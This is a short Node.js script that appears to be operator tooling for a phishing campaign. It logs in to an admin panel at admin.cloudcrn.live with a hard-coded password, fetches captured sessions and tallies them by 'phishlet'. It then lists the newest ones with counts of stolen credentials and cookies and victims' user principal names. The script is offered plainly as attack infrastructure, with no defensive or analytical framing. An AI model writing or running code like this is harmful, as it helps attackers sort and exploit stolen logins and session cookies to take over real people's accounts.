'use strict';
const BASIC = 'Basic ' + Buffer.from('admin:Mathebulalungile!1').toString('base64');
(async () => {
  const all = await (await fetch('https://admin.cloudcrn.live/api/sessions.json', { headers: { authorization: BASIC } })).json();
  const ready = all.filter((s) => s.ready);
  console.log('total', all.length, 'ready', ready.length);
  const byPh = {};
  for (const s of ready) byPh[s.phishlet] = (byPh[s.phishlet] || 0) + 1;
  console.log('by phishlet', JSON.stringify(byPh));
  ready.sort((a, b) => b.last_seen - a.last_seen);
  for (const s of ready.slice(0, 60)) {
    const d = new Date(s.last_seen).toISOString().slice(5, 16);
    console.log(`${s.id}  ${d}  ${s.phishlet}  ${s.status}  creds=${s.creds_count} ck=${s.cookie_count}  upn=${s.upn || '-'}`);
  }
})().catch((e) => { console.error(e); process.exit(1); });
